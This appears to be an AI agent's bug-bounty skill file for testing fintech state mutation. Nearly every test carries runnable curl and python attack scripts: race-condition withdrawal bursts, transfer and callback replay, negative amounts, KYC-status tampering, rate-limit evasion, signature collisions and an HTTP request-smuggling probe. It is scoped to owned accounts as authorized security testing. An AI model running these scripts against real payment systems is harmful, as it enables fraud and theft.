---
name: fintech
aliases: ["state-mutation-workflows"]
category: archetypes
description: "Executable fintech state-mutation procedure: value manipulation on transfer and payment flows, balance race conditions, unit conversion and rounding abuse, transaction replay, idempotency seams, verification gate bypass, multi-axis rate limits, negative amounts, actor substitution, signature canonicalization and parser differentials, with exact curl and python3 per test, decision tree, false positives, evidence bar, chain to impact and platform execution path."
depends_on: [business-logic-mapper, workflow-invariant-testing]
---

# State-Mutation Workflow Testing (Fintech Archetype)

Applications that track value keep a ledger: balances, credits, points, quotas and entitlements that
can be transferred, consumed or paid out. The bug is rarely a weak validator; it is a broken
assumption about state: the server believed the client's number, a callback, that one request arrived
alone, that rounded parts sum to the whole, that a response recorded a gate.

Deliverable: the value-flow map, the invariant register, the probe log with a control per claim, and an
evidence pack showing a server-side delta read from an endpoint that did not write the value. A status
code, a UI total or an echo of your own request is none of them.

Rails belong to **payment-ecommerce**, funding arithmetic to **card-funding-logic**, the invariant
method to **workflow-invariant-testing** and **business-logic**. This skill owns the archetype view:
which mechanisms exist wherever state mutates, the probe for each, and the evidence bar. Identity
documents are the KYC procedure's territory.

## Ownership and boundaries

|Neighbor skill|Owns|Used here for|
|---|---|---|
|payment-ecommerce|payment rails, price and currency intent, discounts, provider quirks|T2, T3, T6, T11 hand rail detail to it|
|card-funding-logic|funding instrument, card source validation, source of funds|T2, T7 edges|
|business-logic|workflow classes, mass assignment, approvals|T8, T10 vocabulary|
|workflow-invariant-testing|machine extraction, invariants, falsifier, evidence|the method, cited|

One root cause, one finding: endpoints behind one missing control attach to it; a different control is
a different finding, and one invariant is not reported twice because two surfaces render it.

## Scope gate

1. Scope: `program_intel` with `action="scope"`, `platform` and `handle` confirms the host is in
   scope; `action="detail"` gives the summary. It returns no policy text, so sandbox, test-account and
   rate-limit rules come from the program page and go into a fact first. No policy text means no
   financial action.
2. Identity: two researcher-owned test accounts via `obsidra_test_account` (`action="plan"` before
   `action="register"`, at most 2 per call, 8 per target, 60 s cooldown) and one owned value object
   each. Never a customer account, card, wallet or object, even when an id is guessable.
3. Volume: real value moves only in a sandbox, test merchant or test instrument. With none, the
   finding is the missing control plus arithmetic on owned objects. Six requests per hypothesis, two
   owned objects per invariant, at most four concurrent requests, stop at the first proof.
4. State: restore every mutation, say what could not be restored, mask identifiers. Never withdraw,
   spend or cash out created value; prove the corrupted number with a follow-up read.

## Discovery signals

|Signal|Where|Why it matters|
|---|---|---|
|Balance, credit, points, quota or seat counter|Feature, traffic, bundle|Value is a number the client can name|
|Multi-unit support (currencies, tokens, measures)|Feature, schema|Conversion and rounding are boundaries|
|Fee, tax, rate or commission field|Traffic body|Recomputation is often skipped|
|Idempotency key, reference, provider callback|Header, body, docs|Replay and per-service dedupe gaps|
|Installment, split, duration, frequency|Traffic body|User-supplied divisor feeds rounding|
|Verification or step-up gate|Feature|The gate may live in the response|
|Rate limit headers and reset timestamps|Response headers|Window and identity axes|
|Actor, payer, beneficiary, merchant ids|Transfer body|Authorization checks one identifier|
|Transactional email, receipt, statement, PDF|Inbox, feature|Tokens in secondary documents|
|CDN or load balancer in front of the API|Recon, headers|Edge and origin parse differently|

## Mechanism table

|Mechanism|The assumption that breaks|Test|
|---|---|---|
|Client-computed amount|Server recomputes from its own state|T2|
|Unit code swap|The number carries one unit|T2|
|Fee removal or zeroing|Fee derived server side|T2|
|Source substitution|Stored method belongs to caller|T2, T10|
|Partial fulfillment|Completion needs the full amount|T2|
|Resource-bound CSRF token|Token rotates per use|T2|
|Rounding direction|Rounded parts sum to the whole|T3|
|Client-supplied rate|Rate comes from a server quote|T3|
|Stale rate window|Refresh invalidates open quotes|T3|
|Triangle arbitrage|Internal rates are consistent|T3|
|Precision truncation|One truncation policy end to end|T3|
|Check-then-write balance|Validation and mutation atomic|T4|
|Ledger conservation|Balance equals sum of entries|T4|
|Deposit-withdrawal coupling|Pending deposit not spendable|T4|
|Multi-account transfer|Value conserved across accounts|T4|
|Reversal window|Reversal stops when settled|T4, T5|
|Duplicate submission|One event one durable effect|T5|
|Reference reuse|Transaction reference is unique|T5|
|Pending-to-complete replay|Terminal states absorbing|T5|
|Cross-service idempotency|The composition deduplicates|T6|
|Partial settlement|Steps commit or roll back together|T6|
|Callback authentication|Callbacks signed and deduplicated|T6|
|Verification gate in client|Gate recorded server-side|T8|
|Re-verification on change|Identity changes re-trigger review|T8|
|Limit window boundary|Counter keyed to fixed window|T9|
|Limit identity axis|Limit bound to durable identity|T9|
|Per-operation limit|There is an aggregate cap|T9|
|Pending operations|Pending items count toward cap|T9|
|Negative amount|Amount is non-negative|T7|
|Signed to unsigned cast|A negative cannot exist downstream|T7|
|Minimum amount|A floor is enforced|T7|
|Zero amount|Zero has no side effect|T7|
|Actor tuple|Every identifier is authorized|T10|
|Self-referential transfer|Payer differs from beneficiary|T10|
|Signature canonicalization|The signed bytes are injective|T11|
|Parameter ordering|Signature covers the exact field set|T11|
|Amount equality|Intent and confirmation compared|T11|
|Signature freshness|Timestamp is enforced|T11|
|Transactional link hygiene|Mail uses HTTPS and scoped tokens|T12|
|PDF and receipt rendering|Descriptions render as text|T12|
|Edge versus origin parity|CDN and origin parse identically|T13|

## Decision tree

```text
Value-bearing or state-changing endpoint:
- Amount/price/fee/rate/unit/divisor? -> control (T2), numeric edges (T7);
    count or duration feeds division -> divisor collapse, sum check (T3);
    currency or unit selector -> unit, rate, triangle abuse (T3).
- Balance, quota or counter? -> sequential control then parallel burst (T4);
    read the ledger sum, never the writing response.
- Idempotency key, reference or callback? -> verbatim replay (T5); cross-service
    replay, partial settlement (T6).
- Verification, approval or step gate? -> call the gated endpoint directly (T8);
    identity documents -> KYC procedure, not here.
- Stated limit, quota or payout cap? -> window, identity, channel, denomination,
    pending axes (T9).
- Payer, beneficiary, merchant or source id? -> substitute each, two ledgers (T10).
- Signed, quoted or amount-confirmed? -> canonical form and field set, amount
    equality at confirmation (T11).
- Token or link in email, receipt, statement? -> mail types, links, PDFs (T12).
- Behind a CDN or load balancer? -> normalization and framing differential (T13).
Impact: whose value moved, how repeatable, which boundary -> chain table.
```

## Test 1: Value-flow map, ledger baseline and invariant register

Rows are value objects (wallet, credit, points, quota, seat, entitlement); columns are read, credit,
debit, transfer, expire, refund, payout. For each cell record the endpoint, the server's value, the sum
of its ledger entries, and the endpoint that gives the same fact from another code path. Write the
invariants: conservation, non-negativity, monotonicity, one event one effect, sum of parts equals the
whole, terminal states absorbing, fee plus net equals gross, per-principal limits.

```python
#!/usr/bin/env python3
# Invariant check: does the stated balance equal the sum of its ledger entries?
# Usage: python3 ft_ledger.py https://app.example.test <token-A> <owned-wallet-id>
import json, sys, urllib.request
B, TOK, WID = sys.argv[1], sys.argv[2], sys.argv[3]
def get(path):
    req = urllib.request.Request(B + path, headers={"Authorization": "Bearer " + TOK})
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.loads(r.read().decode())
def minor(v):
    return int(round(float(v) * 100))
wallet, ledger = get(f"/api/v1/wallets/{WID}"), get(f"/api/v1/wallets/{WID}/ledger?limit=200")
entries = ledger["items"] if isinstance(ledger, dict) else ledger
total = sum(minor(e.get("amount", 0)) for e in entries)
print(f"balance={minor(wallet['balance'])} entries={len(entries)} ledger_sum={total} "
      f"delta={minor(wallet['balance']) - total} holds={wallet.get('holds')}")
```

A nonzero delta before you send anything is a parse problem, not a bug. Keep baseline hashes.

## Test 2: Value manipulation at the request boundary

Every field the client can name is a server-side omission candidate: amount, unit, fee, source,
completion flag. Control first (a legitimate write read back from the ledger), then one change per
request.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
SRC="<owned-account-A-id>"; DST="<owned-account-B-id>"; FOREIGN="<foreign-method-id>"
for body in \
 "{\"fromAccountId\":\"$SRC\",\"toAccountId\":\"$DST\",\"amount\":100,\"currency\":\"USD\",\"fee\":0}" \
 "{\"fromAccountId\":\"$SRC\",\"toAccountId\":\"$DST\",\"amount\":1,\"currency\":\"USD\",\"fee\":0}" \
 "{\"fromAccountId\":\"$SRC\",\"toAccountId\":\"$DST\",\"amount\":100,\"currency\":\"JPY\",\"fee\":0}" \
 "{\"fromAccountId\":\"$SRC\",\"toAccountId\":\"$DST\",\"amount\":100,\"fee\":-100,\"feeOverride\":0}" \
 "{\"fromAccountId\":\"$SRC\",\"toAccountId\":\"$DST\",\"amount\":1,\"complete\":true}" \
 "{\"fromAccountId\":\"$SRC\",\"toAccountId\":\"$DST\",\"amount\":100,\"paymentMethodId\":\"$FOREIGN\"}"; do
  curl -sS -X POST "$B/api/v1/transfers" -H "Authorization: Bearer $TOK" \
    -H 'Content-Type: application/json' -d "$body" | python3 -m json.tool | head -6
done
curl -sS "$B/api/v1/wallets/<owned-wallet-id>/ledger?limit=10" -H "Authorization: Bearer $TOK"
```

Read back after every accepted case: both ledgers, the order, the fee line. A 200 that moved no value
is a control gap, not a finding. A CSRF token tied to this resource that survives the write can be
replayed for the life of the resource.

## Test 3: Unit conversion, rate and rounding abuse

Conversion stacks two invariants: the rate must be server-authoritative and current, and the sum of
rounded parts must equal the whole in the direction the product claims. The highest-yield parameter is
a user-supplied divisor: installment count, split count, duration or frequency.

```python
#!/usr/bin/env python3
# Round-trip gain, divisor collapse and residual direction in one run.
# Usage: python3 ft_units.py https://app.example.test <token-A>
import json, sys, urllib.request
B, TOK = sys.argv[1], sys.argv[2]
def call(method, path, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(B + path, data=data, method=method,
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + TOK})
    with urllib.request.urlopen(req, timeout=20) as r:
        return json.loads(r.read().decode() or "{}")
start = call("GET", "/api/v1/wallets/me")["balance"]
for _ in range(20):
    quote = call("POST", "/api/v1/quotes", {"from": "USD", "to": "EUR", "amount": 333})
    call("POST", "/api/v1/conversions", {"quoteId": quote["id"]})
    quote = call("POST", "/api/v1/quotes", {"from": "EUR", "to": "USD", "amount": 333})
    call("POST", "/api/v1/conversions", {"quoteId": quote["id"]})
print("rounds=20 delta:", call("GET", "/api/v1/wallets/me")["balance"] - start)
sched = call("POST", "/api/v1/debts/<owned-debt-id>/schedules", {"count": 1000})
parts = sum(float(p["amount"]) for p in sched.get("installments", []))
whole = float(sched.get("total", 0))
print(f"parts={len(sched.get('installments', []))} sum={parts:.6f} residual={whole - parts:.6f}")
print(call("POST", "/api/v1/conversions", {"from": "USD", "to": "EUR", "amount": 333, "rate": "99.99"}))
```

Separate three claims: gain direction, persistence (did the stored balance or obligation change, not
the preview), and repetition (a loop with measured slope is the finding).
Triangle arbitrage is A to B to C to A once; precision truncation is one amount through two steps that
truncate differently; the stale window is a quote converted after its stated expiry.

## Test 4: Balance race conditions and ledger inconsistency

The sequential control comes first: a second request the business rule rejects proves the rule. Then
run the parallel burst with a frozen round balance, so the overrun is (accepted - 1) times the amount.
Read the ledger after, and prove the corrupted value is authoritative with one ordinary follow-up.

```python
#!/usr/bin/env python3
# Sequential control, then a bounded parallel burst of identical withdrawals.
# Usage: python3 ft_race.py https://app.example.test <token-A> <owned-account-id>
import json, sys, threading, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor
B, TOK, ACC = sys.argv[1], sys.argv[2], sys.argv[3]
AMOUNT = 2000  # exactly the owned balance; keep it round so the overrun is self-evident
HDR = {"Content-Type": "application/json", "Authorization": "Bearer " + TOK}
def withdraw(i):
    body = json.dumps({"accountId": ACC, "amount": AMOUNT, "currency": "USD"}).encode()
    req = urllib.request.Request(B + "/api/v1/withdrawals", data=body, method="POST", headers=HDR)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
def available():
    req = urllib.request.Request(B + "/api/v1/accounts/" + ACC, headers=HDR)
    return json.load(urllib.request.urlopen(req, timeout=20))["available"]
print("before:", available(), "controls:", withdraw(-1), withdraw(-2))
barrier = threading.Barrier(10)
def burst(i):
    barrier.wait()
    return withdraw(i)
with ThreadPoolExecutor(max_workers=10) as pool:
    codes = list(pool.map(burst, range(10)))
accepted = [c for c in codes if c in (200, 201, 202)]
print("accepted:", len(accepted), "overrun:", (len(accepted) - 1) * AMOUNT, "after:", available())
```

The same family fired as pairs: a deposit and withdrawal in one window (is a pending deposit
spendable?), two owned accounts transferring to each other at once, and a reversal while the original
is processing. After the burst read available balance, ledger sum, holds and accepted count. A single
slow response is not the bug; multiple accepted state changes are (double spend); a single-packet HTTP/2
send tightens the window when the stack allows it. If balance differs from the sum of entries, that
difference is the finding's arithmetic.

## Test 5: Transaction replay and reference reuse

Repetition beats cleverness: a non-idempotent endpoint shows up sequentially with a simpler proof.
Replay the captured request verbatim, then count durable effects. Escalate to concurrency only when
sequential replay is blocked.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
BODY='{"fromAccountId":"<owned-A>","toAccountId":"<owned-B>","amount":100,"currency":"USD"}'
curl -sS -X POST "$B/api/v1/transfers" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -H 'Idempotency-Key: <captured-key>' -d "$BODY" \
  | tee /tmp/ft-transfer.json | python3 -m json.tool
for i in 1 2 3 4 5; do
  echo "replay=$i status=$(curl -sS -o /tmp/ft-r.json -w '%{http_code}' \
    -X POST "$B/api/v1/transfers" -H "Authorization: Bearer $TOK" \
    -H 'Content-Type: application/json' -H 'Idempotency-Key: <captured-key>' -d "$BODY")"
done
curl -sS "$B/api/v1/wallets/<owned-wallet-id>/ledger?limit=20" -H "Authorization: Bearer $TOK"
```

Count durable effects from a different endpoint: transfer count, ledger rows, credited balance,
entitlement. A duplicate response with one durable effect is correct; two effects from one intent is
the finding. Also test reference reuse (two transactions, one reference, looking for the second
inheriting the first's settlement state), pending-to-complete replay, reversal replay, a key owned by A
replayed by B, and key reuse after a delay.

## Test 6: Cross-service settlement and idempotency across the seams

When money moves through several services (gateway, ledger, provider), each may enforce idempotency on
its own, but the composition does not. Test the seams: the callback, the second service that sees the
same key, and the step that fails between them.

```bash
for i in 1 2 3 4 5; do
  curl -sS -o /tmp/ft-cb.json -w "replay=$i status=%{http_code}\n" \
    -X POST "https://pay.example.test/api/v1/callbacks/provider" \
    -H 'Content-Type: application/json' -H 'X-Provider-Signature: <captured-signature>' \
    -d '{"eventId":"evt_<captured-id>","type":"payment.succeeded",\
"intentId":"<owned-intent-id>","amount":5000}'
done
curl -sS "https://app.example.test/api/v1/payment-intents/<owned-intent-id>" \
  -H "Authorization: Bearer <test-account-A-token>" | python3 -m json.tool | head -20
# Partial settlement: fail the middle step, then read whether step 1 rolled back.
A="Authorization: Bearer <test-account-A-token>"; B="https://app.example.test"
for step in debit credit; do
  curl -sS -X POST "$B/api/v1/settlements" -H "$A" -H 'Content-Type: application/json' \
    -d "{\"intentId\":\"<owned-intent-id>\",\"step\":\"$step\",\"toAccountId\":\"<rejected-id>\"}"
done
curl -sS "$B/api/v1/wallets/me/ledger?limit=5" -H "$A"
```

The divergence window is the finding: after step 2 fails, does the debit from step 1 still stand, and
does the user see a credit the merchant never received (or the reverse)? State which ledger row is
orphaned and which endpoint exposes it. A callback replayed five times whose balance moves each time is
a duplicated credit; five identical responses with one durable credit is correct. Reference collision
is the same seam from the other side.

## Test 7: Negative, zero, overflow and minimum-amount edges

Degenerate values are where checks are skipped rather than failed. Send the whole family against one
value-movement endpoint, then read the authoritative state after each accepted case.

```python
#!/usr/bin/env python3
# Negative, zero, overflow and minimum edges on one owned value-movement endpoint.
# Usage: python3 ft_negative.py https://app.example.test <token-A>
import json, sys, urllib.request, urllib.error
B, TOK = sys.argv[1], sys.argv[2]
CASES = [("negative", -1), ("zero", 0), ("negative-small", -0.01), ("min-int", -2**63),
         ("below-minimum", 0.0001), ("scientific", 1e-7), ("string", "-1"), ("null", None)]
def post(amount):
    body = json.dumps({"fromAccountId": "<owned-A>", "toAccountId": "<owned-B>",
                       "amount": amount, "currency": "USD"}).encode()
    req = urllib.request.Request(B + "/api/v1/transfers", data=body, method="POST",
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + TOK})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(140).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(140).decode("utf-8", "replace")
for label, amount in CASES:
    print(label, amount, post(amount))
```

A negative transfer that reverses the flow (debit becomes credit) is the classic. A zero-amount
operation that changes state (creates an object, fires a webhook) is a side-effect finding even though
no value moved. A negative cast to unsigned downstream shows up as an enormous positive balance:
compute 2**64 minus the input and look for it. A below-minimum amount breaks whatever the floor
protected (fee floor, fraud check, rounding policy).

## Test 8: Verification, approval and step-gate bypass

Ask where the pass or fail fact is stored. In session or database it must be breached elsewhere; in
the response, local storage or a client flag it is bypassable. Synthetic documents and liveness
belong to the KYC procedure; status fields are tested by writing them and re-reading capability.

```bash
B="https://app.example.test"; TOK="<unverified-test-account-token>"
for path in "payouts/accounts" "withdrawals" "cards" "api-keys" "transfers"; do
  echo "path=$path status=$(curl -sS -o /tmp/ft-g.json -w '%{http_code}' \
    "$B/api/v1/me/$path" -H "Authorization: Bearer $TOK") body=$(head -c 100 /tmp/ft-g.json)"
done
curl -sS -X PATCH "$B/api/v1/me" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"kycStatus":"approved","verificationState":"verified","tier":2}' | python3 -m json.tool
curl -sS -X POST "$B/api/v1/payouts/accounts" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -d '{"currency":"USD"}' | python3 -m json.tool
curl -sS -X POST "$B/api/v1/me/verification/finalize" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -d '{}' | python3 -m json.tool
curl -sS -X PATCH "$B/api/v1/me" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -d '{"legalName":"<synthetic-name-2>"}'
curl -sS "$B/api/v1/me/verification" -H "Authorization: Bearer $TOK" | python3 -m json.tool
```

The impact is a capability the server accepts, not a page that renders: perform the privileged action
and read its durable effect (payout account created, transfer initiated, limit raised). Partial
verification counts only when a skipped step leaves a capability you should not have; re-verification
only when the changed detail is one policy says must be re-checked.

## Test 9: Multi-axis rate limit circumvention

A limit is a key, a window and a counter. Find all three, then move one axis at a time. Read the reset
timing from the server, not the client clock, and test both sides of the boundary.

```python
#!/usr/bin/env python3
# Axis matrix for one per-operation limit. Owned accounts only; small counts.
# Usage: python3 ft_limits.py https://app.example.test <token-A> <token-A2>
import json, sys, urllib.request, urllib.error
B, TOK, TOK2 = sys.argv[1], sys.argv[2], sys.argv[3]
def post(amount=10, currency="USD", headers=None, token=None):
    h = {"Content-Type": "application/json", "Authorization": "Bearer " + (token or TOK)}
    h.update(headers or {})
    req = urllib.request.Request(B + "/api/v1/payouts", method="POST", headers=h,
        data=json.dumps({"amount": amount, "currency": currency}).encode())
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.headers.get("X-RateLimit-Reset")
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("X-RateLimit-Reset")
def run(label, n=3, **kw):
    out = [post(**kw) for _ in range(n)]
    print(f"{label:<20} codes={[c for c, _ in out]} reset={out[-1][1]}")
run("control")
run("rotate device", headers={"X-Device-Id": "researcher-device-2"})
run("rotate session", token=TOK2)
run("rotate channel", headers={"User-Agent": "mobile-app/1.0"})
run("denomination split", amount=1)
```

Each axis is a claim: window boundary (either side of the reset stamped in the response, e.g. 23:59
then 00:01), identity (per IP, session, account, device, API key, channel: rotate the one the counter
ignores), denomination splitting under a per-operation cap, unit arbitrage, multi-channel (API, mobile
and web on one shared limit), and pending accumulation (many pending operations that pass, finalized
together). A rejected request that still consumes quota makes the limit a denial-of-service primitive.

## Test 10: Actor, payer, beneficiary and merchant substitution

Any endpoint that moves value has at least three identifiers: who acts, who pays, who receives. Most
authorization checks cover one. Substitute each independently while keeping everything else constant,
then read both sides of the ledger.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
for body in \
 '{"payerId":"<owned-A>","beneficiaryId":"<owned-merchant>","merchantId":"<owned-merchant>","amount":100,"currency":"USD"}' \
 '{"payerId":"<owned-A>","beneficiaryId":"<owned-B>","merchantId":"<owned-merchant>","amount":100,"currency":"USD"}' \
 '{"payerId":"<owned-A>","beneficiaryId":"<owned-A>","merchantId":"<owned-merchant>","amount":100,"currency":"USD"}' \
 '{"payerId":"<owned-B>","beneficiaryId":"<owned-merchant>","merchantId":"<owned-B>","amount":100,"currency":"USD","splitId":"<owned-split-id>"}'; do
  echo "body=$body"
  curl -sS -X POST "$B/api/v1/payments" -H "Authorization: Bearer $TOK" \
    -H 'Content-Type: application/json' -d "$body" | python3 -m json.tool | head -5
done
curl -sS "$B/api/v1/wallets/me" -H "Authorization: Bearer $TOK" | python3 -m json.tool
```

A self-referential transfer that increases the balance creates value from nothing; one that decreases
it destroys value. Both are findings with different severity. A merchant swap that succeeds redirects
settlement; read the owned merchant's ledger as the second endpoint so the redirect is provable. The
payer downgrade on a split or group payment applies the same primitive to a third identifier.

## Test 11: Payment signature, canonicalization and confirmation equality

A signature is only as strong as the injectivity of the bytes it covers. Recover the canonical form
from the client bundle (`js_pipeline`) or the sandbox docs, or probe it by flipping bits, then look for
two different requests that produce one signed string, or a signature that covers a different field set
than the server acts on.

```python
#!/usr/bin/env python3
# Canonicalization collisions against a recovered signing routine.
import hashlib, hmac
KEY = b"<signing key from the client bundle or sandbox config>"
def join_unescaped(values):
    return hmac.new(KEY, "|".join(values).encode(), hashlib.sha256).hexdigest()
def concat(values):
    return hmac.new(KEY, "".join(values).encode(), hashlib.sha256).hexdigest()
print("delimiter shift:", join_unescaped(["1", "2|3"]) == join_unescaped(["1|2", "3"]))
print("no-delimiter:", concat(["100", "USD", "shop"]) == concat(["1", "00USD", "shop"]))
print("signed A:", join_unescaped(["100", "USD", "shop"]))
print("signed B:", join_unescaped(["100|USD", "shop", ""]))
```

Send the colliding pair with the same signature header: `amount=1, description=2|3` and
`amount=1|2, description=3` are one signed string under naive joining, so acceptance of both proves the
signature does not bind the parsed fields. Test parameter ordering by adding a field that sorts earlier
and seeing whether the server recomputes over its own list or the request's. Test freshness by signing,
waiting past the stated TTL and replaying. The highest-impact variant is the amount-equality gap
(intent for 5000, confirmation for 50, never compared): read the settled amount and the delivered order
separately.

## Test 12: Email, receipt, statement and PDF link hygiene

Transactional mail is a second delivery channel for tokens. Trigger every type the platform sends
(signup, reset, invoice, receipt, statement, alert) and inspect every link, not only the primary one.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
for path in "auth/password-reset" "invoices/<owned-invoice-id>/receipt" \
            "statements/<owned-period>/send" "alerts/test"; do
  echo "path=$path status=$(curl -sS -o /dev/null -w '%{http_code}' -X POST "$B/api/v1/$path" \
    -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{}')"
done
curl -sS -o /tmp/ft-statement.pdf "$B/api/v1/statements/<owned-period>.pdf" \
  -H "Authorization: Bearer $TOK"
python3 -c 'd=open("/tmp/ft-statement.pdf","rb").read(); print("bytes:",len(d),
"uri_annots:",d.count(b"/URI"),"injected:",b"example-attacker.test" in d)'
```

Pull the captured bodies with `obsidra_test_account` `action="email_check"` (`subject_contains`,
`link_regex`) and list every URL: an http scheme (protocol downgrade), a token in a secondary mail
while the primary reset is hardened, a token in a statement link, and a description that becomes a
clickable link in the PDF or receipt (rendering injection). A token-bearing link is not a finding:
fetch it twice to prove single-use or replay, then state what the token authorizes.

## Test 13: Parser differential at the edge

When a CDN or load balancer fronts the value API, edge and origin can disagree about the same bytes.
Establish divergence with path spellings first, but treat the framing work as its own finding class.

```bash
B="https://app.example.test"; ORIGIN="<origin-host>"
for p in "/api/v1/../admin" "/api/v1/%2e%2e/admin" \
         "/api/v1/transfers%00.json" "/api/v1/transfers;.json"; do
  edge=$(curl -sS --path-as-is -o /tmp/ft-pd.json -w '%{http_code} %{size_download}' "$B$p")
  orig=$(curl -sS --path-as-is -o /tmp/ft-pd-o.json -w '%{http_code} %{size_download}' \
    "https://$ORIGIN$p" -H "Host: $ORIGIN")
  echo "path=$p edge=$edge origin=$orig differ=$([ "$edge" != "$orig" ] && echo yes || echo no)"
done
printf 'POST /api/v1/transfers HTTP/1.1\r\nHost: app.example.test\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG' \
  | openssl s_client -quiet -connect app.example.test:443 -servername app.example.test 2>/dev/null | head -15
```

If edge and origin disagree on normalization, route matching or status, the edge is an independent
parser and the four canonical probes (CL.TE, TE.CL, TE.TE, H2.CL) are worth trying on value endpoints;
an HTTP/2 front end also raises H2 to HTTP/1.1 downgrade and H2.CL. Character fuzzing at the routing
layer (`@`, backslash, `;`, `..`, null byte, encoded slash) is a stack fingerprinter: an error naming
an internal host in a financial API is its own information-disclosure finding.

## Validation

1. The invariant is one falsifiable sentence naming the server value that differs: balance equals the
   sum of entries, parts sum to the whole, one intent one settlement, the cap holds, the fee is taken.
2. A control passed: the canonical request on a fresh owned object gave the intended result, and the
   over-limit, out-of-order or duplicate call was rejected first.
3. The crossing is one variable from the control: same principal and headers, one changed field, one
   extra request, one different service.
4. The delta is read from a named endpoint that did not write the value, with arithmetic and
   timestamp; a second session agrees, so it is durable state.
5. Impact is bounded arithmetic: delta per action times repeats, capped by owned objects and the
   documented limit. Every mutation restored or explained, nothing cashed out.

## False positives

- A UI total the server corrects at settlement is the control working; only persisted divergence counts.
- One tampered request with no durable effect and no second-surface read is unproven.
- A negative UI balance is an artefact until an ordinary follow-up action consumes it.
- A rounding difference counts only when it favours the attacker or duplicates value, and only after
  the persisted balance or obligation changed.
- A duplicate response with one durable effect is correct; two effects from one intent is the finding.
- A 429 difference alone is not a bypass; the operation must have succeeded past the cap.
- Sending an invite, quote or payout request is not a capability; the effect must materialize.
- A fresh-cart total is intended; payment at the stale value is required.
- A signature difference with no accepted request is a parser curiosity; a stale quote rejected at
  conversion is the TTL control working.
- A predictable id or readable reference is not a vulnerability by itself; the flow accepting it is.

## Chain to impact

|Chain|Steps|Severity shape|
|---|---|---|
|Value tampering|Tampered amount or fee accepted at confirmation|High when repeatable|
|Stale intent|Object mutated elsewhere, settled at the old value|High to critical|
|Unit conversion|Unit or rate swap at the wrong rate, delta persists|High|
|Rounding collapse|Client divisor zeroes installments or parts|High if obligation changes|
|Duplicate credit|Replay or idempotency gap credits twice|High with repeats|
|Balance race|Parallel writes overspend a balance or quota|High with concurrency|
|Cross-service settlement|Replay settles twice; orphaned debit|High to critical|
|Verification gate|Capability before verification or after change|High if it moves funds|
|Limit bypass|Rotated axis permits over-limit value|Medium to high|
|Actor substitution|Foreign payer, beneficiary or merchant|High to critical|
|Signature collision|Two different requests, one valid signature|Critical|
|Amount equality gap|Intent and confirmation amounts diverge|Critical|

|Edge parser gap|Desync or routing differential bypasses an edge rule|High to critical|

## Evidence bar

- The value-flow map: object, endpoints, and which endpoint is authoritative for each read.
- The invariant register: one falsifiable sentence, witness, falsifier, control per invariant.
- Baseline reads: endpoint, status, body hash, server time, ledger sum.
- The crossing: request lines or traffic ids, principal, timestamps, one changed variable.
- The delta: after-read from a different endpoint, the arithmetic, durable object count.
- The restore statement: what changed, what was reverted, requests spent.

Rejected: a status code alone; a client-rendered total; an echo of your own write; a screenshot with no
server read; a single 200 with no state change; a race with no sequential control; a callback replay
with no ledger read; value created but never read back. State the frequency and the cap you hit.

## Platform execution path

1. `chain-building` with `vulnclass="payment-abuse"` before the first probe for the chain skeleton
   and proof bar; `text` with the finding summary when the class does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` confirms each host is in scope;
   `action="detail"` gives the summary. It returns no policy text, so financial-action and sandbox
   rules come from the program page and go into a fact first.
3. `obsidra_test_account` with `action="plan"` and `host` or `signup_url`; `action="register"` with
   `max_accounts=2` and `roles`; `action="list"` for ids; `action="reveal"` with `reveal=true` only
   for a needed credential; `action="email_check"` with `subject_contains` or `link_regex`;
   `action="delete"` at the end.
4. `traffic_search` with `host` and `contains` for paths (`transfer`, `wallet`, `ledger`, `payout`,
   `convert`, `quote`, `callback`, `limits`) or `body_contains` for fields (`amount`, `fee`,
   `currency`, `rate`, `idempotency`), `limit` at most 10, paging with `page`; `traffic_get` with the
   row `id` for exact replay bytes; `traffic_blob` with `hash`.
5. `browser_session` with `action="open"`, `action="navigate"`, `action="checkpoint"`, `action="har"`;
   `js_pipeline` on the bundle for pricing maths, limit constants, canonicalization function and
   signing key; `recon_run` with `source="wayback"` and the exact `target` for retired endpoints.
6. `insert_assets` with one `endpoint` asset per value action: `url`, `method`, `params` shaped as
   `{location, name, value, type}`.
7. `record_fact` once per verdict: `summary`, `detail` with invariant, baseline, crossing and
   arithmetic, `evidence` one line per case, `confidence` observed or inferred, `facts[]` for batches.
8. `report_finding` with `vulnclass="payment-abuse"`, `severity`, `summary`, `evidence`,
   `description` (root cause, no narration), `impact` (whose value moved, arithmetic), `remediation`,
   `asset_ids`, `intent_id`, `traffic_refs` with roles `baseline`, `proof`, `verification`,
   `supporting`; `name` at class plus endpoint within 96 characters.
9. `bind_finding_traffic` with the standalone `finding_id` and verified `traffic_refs`, then
   `get_finding_traffic` before `update_finding_report` with the `evidence_version` read;
   `list_findings` first for duplicates; `honeypot_check`; `add_task_hint` for a handoff.

## Corpus basis

Mechanisms from a public write-up, by `WRITEUP-CORPUS.jsonl` record id:

|Id|What it establishes here|
|---|---|
|`synack-045`|Price fixed at intent creation, never re-derived; a second surface mutated the cart. T2.|
|`synack-003`|Client-controlled installment count zeroed each rounded part; parts are not the whole. T3.|
|`synack-067`|Validation and mutation separate, so N requests validated one pre-debit balance. T4.|
|`synack-052`|The gate verdict lived in the response, never recorded server-side. T8.|
|`synack-049`|A privilege flag from the server, flipped in the response, enabled an unentitled write. T8.|
